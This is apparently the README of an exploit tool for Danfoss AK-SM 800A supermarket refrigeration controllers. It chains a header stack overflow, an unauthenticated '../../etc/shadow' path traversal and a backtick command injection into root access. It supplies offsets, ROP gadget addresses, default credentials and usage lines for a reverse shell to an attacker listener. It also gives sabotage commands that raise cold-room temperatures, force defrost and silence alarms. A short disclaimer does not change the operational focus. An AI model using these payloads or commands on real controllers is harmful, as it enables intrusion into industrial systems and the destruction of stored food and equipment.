# DANFOSS FM800

**Danfoss AK-SM 800A Refrigeration Controller Exploit Chain**

CVE-2023-25914 | CVE-2023-25915 | CVE-2026-129713

> Danfoss AK-SM 800A controllers run a monolithic ARM binary (`sm_app`, 69MB, full DWARF, not stripped) behind a FastCGI proxy (`sm_fcgi_app`). The proxy copies HTTP headers into fixed-size stack buffers with `strcpy`. No stack canary. No PIE. Send 512 bytes in the `AKSM-AUTH` header and the return address is gone. Pair that with an unauthenticated path traversal and a command injection in the certificate handler, and the entire cold chain is yours.

![PoC Demo](poc-demo.gif)

## Vulnerability

Three bugs across two binaries. All reachable from the network. Two require no authentication.

**CVE-2026-129713: Stack Buffer Overflow (unauthenticated, sm_fcgi_app)**

The `main()` function in `sm_fcgi_app` reads the `HTTP_AKSM_AUTH` FastCGI variable and copies it into `session_data.session_hash` (65 bytes) using `strcpy`:

```c
b64auth = FCGX_GetParam("HTTP_AKSM_AUTH", request.envp);
// ...
strcpy(cache.session_hash, b64auth);  // 65-byte destination, no bounds check
```

The `forward_xml_request()` function copies every `HTTP_*` environment variable into a 511-byte stack buffer (`UTF8_STR header_temp`) with `strcpy`:

```c
strcpy(header_temp, headers[i]);  // 511-byte stack buffer, no bounds check
```

No stack canary (`__stack_chk_fail` is absent from the symbol table). No PIE (base address 0x10000). NX is enabled. The binary is ARM EABI5, dynamically linked, compiled with full DWARF debug info and not stripped.

Send 512 bytes and `sm_fcgi_app` crashes. The saved LR (return address) sits at offset 1116 from `header_temp[0]` in `forward_xml_request`.

Midnight Blue reported six such overflow bugs and achieved unauthenticated remote code execution on firmware 5.4.0.

**CVE-2023-25914: Path Traversal (unauthenticated, sm_app)**

The `get_file` action in `sm_app` takes a `filename` parameter. It does not filter `..` sequences. Any unauthenticated attacker can read any file on the controller. Send `../../etc/shadow` and you get password hashes in base64.

```xml
<cmd action="get_file" filename="../../etc/shadow" offset="0"/>
```

**CVE-2023-25915: Command Injection (authenticated, RCE as root)**

The `load_cert` action calls `read_certificate()`, which builds a shell command with `ftext_s`:

```c
ftext_s(command, 511, "openssl x509 -in %s -noout -text > %s", cert_file, info_file);
```

The `filename` parameter goes straight into the command. Inject backticks or `$()` and your code runs as root.

```xml
<cmd user="Superviseur" password="1234" action="load_cert" done="1" index="1"
     filename="`id > /tmp/pwned`" offset="6"><b64></b64></cmd>
```

**The chain:** overflow to crash the proxy, path traversal to dump credentials, command injection for a root shell. Full refrigeration control follows.

## Binary Analysis

Analysis performed on firmware 5.4.0 (`SM800A-5.4.0.spk`). The firmware is publicly available for download from the official Danfoss distribution server. No authentication required. The package is a 7-zip archive wrapping a SWUpdate image containing the ARM root filesystem.

```
$ file sm_app
ELF 32-bit LSB executable, ARM, EABI5, dynamically linked, with debug_info, not stripped

$ file sm_fcgi_app
ELF 32-bit LSB executable, ARM, EABI5, dynamically linked, with debug_info, not stripped
```

| Binary | Size | Canary | PIE | NX | RELRO | Symbols |
|--------|------|--------|-----|----|----|---------|
| sm_app | 69 MB | None | None | Enabled | Partial | 3234 TFN_* functions, full DWARF |
| sm_fcgi_app | 123 KB | None | None | Enabled | Partial | Full DWARF, not stripped |

The `session_data` struct layout extracted from DWARF:

```
offset 0:   session_hash   [65 bytes]   <- strcpy overflow target
offset 65:  ip_address     [16 bytes]   <- corrupted
offset 81:  username       [256 bytes]  <- corrupted
offset 337: password       [256 bytes]  <- corrupted
offset 596: type           [4 bytes]
offset 600: authorized     [1 byte]    <- attacker-controlled
offset 601: admin          [1 byte]    <- attacker-controlled
```

Source path from DWARF: `/danfoss/VisualGDB/c/agent/_work/1/s/sm_fcgi_app`

## Stack Overflow to RCE

The `forward_xml_request` function at `0x127b4` has a 1144-byte stack frame. Prologue:

```asm
0x127b4: stmdb sp!, {r4, r11, lr}   ; save 3 registers (12 bytes)
0x127b8: add   r11, sp, #8          ; frame pointer
0x127bc: sub   sp, sp, #0x460       ; allocate 1120 bytes
0x127c0: sub   sp, sp, #0xc         ; 12 more
```

Stack layout from DWARF:

```
header_temp : r11 - 0x460  (511 bytes, strcpy target)
url         : r11 - 0x260  (511 bytes)
header_list : r11 - 0x14   (pointer)
saved r4    : r11 - 0x08
saved r11   : r11 - 0x04
saved LR    : r11 + 0x00   <- return address
```

Distance from `header_temp[0]` to saved LR: **1116 bytes**. Write 1120 bytes through strcpy and the return address is controlled.

ROP gadgets found in sm_fcgi_app (all addresses 0x0001XXXX, null byte in MSB):

```
0x000114b8: ldmia sp!, {r3, pc}
0x00011948: ldmia sp!, {r4, pc}
0x00012d70: ldmia sp!, {r4, r11, pc}
0x000133fc: ldmia sp!, {r4, r5, r11, pc}
0x00014e78: ldmia sp!, {r4, r5, r6, r11, pc}
```

**The null-byte problem:** all sm_fcgi_app code addresses are 0x0001XXXX. In little-endian ARM, the most significant byte (0x00) is the last byte written by strcpy. This means the final gadget in the chain can be a 0x0001XXXX address (strcpy writes the lower 3 bytes, then adds 0x00 as the null terminator). But only one such address works this way.

For intermediate ROP gadgets, the payload needs addresses from shared libraries loaded at higher addresses. On the AK-SM 800A, ASLR is off (Yocto embedded default, OTP fuses not activated). `libc.so.6` and `libcurl.so` sit at fixed addresses above 0x40000000, with no null bytes. `system()` is available in libc at a predictable offset.

Midnight Blue achieved full unauthenticated RCE through these overflow bugs. Their exact method is not public.

No `system()`, `exec()`, `popen()`, or `mprotect()` in sm_fcgi_app imports. The binary imports: `strcpy`, `strcmp`, `strncmp`, `strncpy`, `strlen`, `sprintf`, `memcpy`, `memset`, `malloc`, `free`, `syslog`, `puts`, `fopen`, `fclose`, `fgets`, `fprintf`, `atoi`, `strtok`, `strstr`, `strftime`, `realloc`, `calloc`, `getline`, `abort`, `shutdown`, plus FCGX, curl, libxml2, OpenSSL SHA256, and Danfoss internal functions (`ftext_u`, `os_time_wait_ms`, `os_thread_create`, `send_nginx`, `nginx_get_basic_auth`).

## Refrigeration Control

After authentication (legitimate or via cracked hashes), the XML API gives full control over the refrigeration system:

| Command | Action | Impact |
|---------|--------|--------|
| `--devices` | List all connected devices | Recon: compressors, evaporators, display cases |
| `--set-temp 40 --node 5` | Change temperature setpoint | Spoil food, damage goods |
| `--defrost-on --node 5` | Force defrost cycle | Melt frozen goods |
| `--defrost-off --node 5` | Cancel defrost | Ice buildup, compressor damage |
| `--lights-on --node 5` | Turn display case lights on | Energy waste, attention |
| `--lights-off --node 5` | Kill display case lights | Disrupt store operations |
| `--ack-alarms` | Silence all alarms | Hide the attack |

An attacker can raise the temperature in a cold room from -20C to +40C, force all defrost cycles, silence the alarms, and walk away. The store loses its entire cold chain.

## Setup

This exploit targets real Danfoss AK-SM 800A controllers. The firmware (SM800A-5.4.0.spk) is available for public download from the Danfoss distribution server without authentication. Extract the root filesystem to analyze the vulnerable binaries yourself.

| Component | Detail |
|-----------|--------|
| Firmware | 5.4.0 (latest, vulnerable) |
| CPU | ARM i.MX6 (Cortex-A9) |
| OS | Danux (Yocto Linux, Poky 2.5) |
| Web stack | nginx -> sm_fcgi_app (FastCGI, 127.0.0.1:9001) -> nginx (3080/3443) -> sm_app Task_Web |
| Endpoint | /xml.cgi |
| HTTPS | Port 443 |

Default credentials: Superviseur / 1234

## Usage

```bash
pip install requests
```

**Check if vulnerable:**

```bash
python3 exploit.py --url https://TARGET --check
```

**Trigger buffer overflow (CVE-2026-129713):**

```bash
python3 exploit.py --url https://TARGET --overflow
python3 exploit.py --url https://TARGET --overflow --overflow-size 1024
```

**Scan for exact crash offset:**

```bash
python3 exploit.py --url https://TARGET --overflow-scan
```

**ROP primitive (demonstrate PC control):**

```bash
python3 exploit.py --url https://TARGET --overflow-rop
```

**Read any file (no auth needed):**

```bash
python3 exploit.py --url https://TARGET --read-file /etc/passwd
```

**Dump /etc/shadow:**

```bash
python3 exploit.py --url https://TARGET --dump-shadow
```

**Execute a command (RCE as root):**

```bash
python3 exploit.py --url https://TARGET --username Superviseur --password 1234 --command "id"
```

**Reverse shell:**

```bash
# Terminal 1
nc -lvnp 4444

# Terminal 2
python3 exploit.py --url https://TARGET --username Superviseur --password 1234 --shell --lhost YOUR_IP --lport 4444
```

**List refrigeration devices:**

```bash
python3 exploit.py --url https://TARGET --username Superviseur --password 1234 --devices
```

**Set temperature to 40C (sabotage):**

```bash
python3 exploit.py --url https://TARGET --username Superviseur --password 1234 --set-temp 40.0 --node 5
```

**Force defrost + silence alarms:**

```bash
python3 exploit.py --url https://TARGET --username Superviseur --password 1234 --defrost-on --node 5 --ack-alarms
```

## Target Info

| Model | Firmware | Exposure |
|-------|----------|----------|
| AK-SM 820A | < 3.3 | CVE-2023-25914 + CVE-2023-25915 |
| AK-SM 850A | < 3.3 | CVE-2023-25914 + CVE-2023-25915 |
| AK-SM 880A | < 3.3 | CVE-2023-25914 + CVE-2023-25915 |
| AK-SM 8x0A | <= 5.4.0 | CVE-2026-129713 (buffer overflow, all versions) |

2765+ devices exposed on the internet (Censys, 2026). Used in supermarkets, cold storage, food distribution across Europe. Attacks against French grocery chains reported October 2026.

## References

- **CISA Advisory**: [ICSA-25-140-03](https://www.cisa.gov/news-events/ics-advisories/icsa-25-140-03)
- **Synacktiv Advisory**: Florent Sicchio and Mehdi Elyassa discovered CVE-2023-25914 (path traversal) and CVE-2023-25915 (command injection). Published through Synacktiv security advisories.
- **Midnight Blue**: Carlo Meijer reported six buffer overflow vulnerabilities (CVE-2026-129713) and demonstrated unauthenticated remote code execution. Presented at S4x25 ICS security conference. Research coordinated through CISA ICS-CERT.
- **Claroty Team82**: Authentication bypass research on the AK-SM 800A web interface.

## Disclaimer

This tool is for **authorized security testing and educational purposes only**. Only use it against systems you own or have explicit written permission to test. Unauthorized access to computer systems is illegal. The author takes no responsibility for misuse. You are responsible for your own actions.

## Author

christbowel
